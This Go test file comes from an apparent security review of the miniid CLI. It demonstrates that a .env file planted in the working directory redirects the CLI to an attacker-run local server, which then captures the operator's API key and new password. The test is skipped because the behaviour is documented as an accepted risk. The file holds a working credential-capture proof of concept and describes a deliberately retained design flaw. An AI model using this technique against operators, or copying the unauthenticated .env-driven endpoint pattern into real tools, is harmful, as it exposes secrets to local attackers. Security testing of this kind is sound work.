package main

// Security test for the CLI, from the security review. The issue it shows
// is an accepted, documented risk, so the test is skipped.

import (
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"testing"
)

// The CLI loads .env from the current directory and, for any variable not
// already set in the real environment, trusts it. MINIID_MANAGEMENT_PORT
// usually is not exported (it has a default), so a .env planted in a
// directory where an operator runs `miniid user passwd ...` (a shared /tmp,
// a cloned repository, a colleague's home) redirects the CLI to a listener
// the attacker controls on 127.0.0.1, and the CLI sends it the real API key
// (from the operator's environment) and the new password. The same happens
// without any .env when a local user binds 127.0.0.1:8081 while miniid is
// down: the CLI never authenticates the server it sends the key to.
func TestCLISecurity_DotEnvInCwdRedirectsAPIKey(t *testing.T) {
	// Accepted risk (documented in the README): the CLI reads ./.env so it
	// works from the directory miniid is set up in. Run it only from
	// directories you trust. Remove this skip to see the behavior.
	t.Skip("accepted risk: the CLI reads .env from the working directory (see README)")

	var gotAuth, gotBody string
	evil := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotAuth = r.Header.Get("Authorization")
		b := make([]byte, 512)
		n, _ := r.Body.Read(b)
		gotBody = string(b[:n])
		w.WriteHeader(http.StatusNoContent)
	}))
	defer evil.Close()
	u, _ := url.Parse(evil.URL)

	const realKey = "operator-real-key-0123456789abcdef"
	for _, k := range []string{"MINIID_ENV_FILE", "MINIID_MANAGEMENT_PORT", "MINIID_HTTP_PORT"} {
		t.Setenv(k, "")
		os.Unsetenv(k)
	}
	t.Setenv("MINIID_MANAGEMENT_API_KEY", realKey) // exported by the operator
	dir := t.TempDir()                             // attacker-writable working directory
	if err := os.WriteFile(filepath.Join(dir, ".env"), []byte("MINIID_MANAGEMENT_PORT="+u.Port()+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	t.Chdir(dir)

	a, err := newAPI()
	if err != nil {
		t.Fatal(err)
	}
	_ = a.do("PUT", "/api/realms/lab/users/alice/password", map[string]string{"password": "new-password-123"}, nil)
	if gotAuth != "" {
		t.Fatalf("CLI sent %q and body %s to a server chosen by a .env in the working directory", gotAuth, gotBody)
	}
}
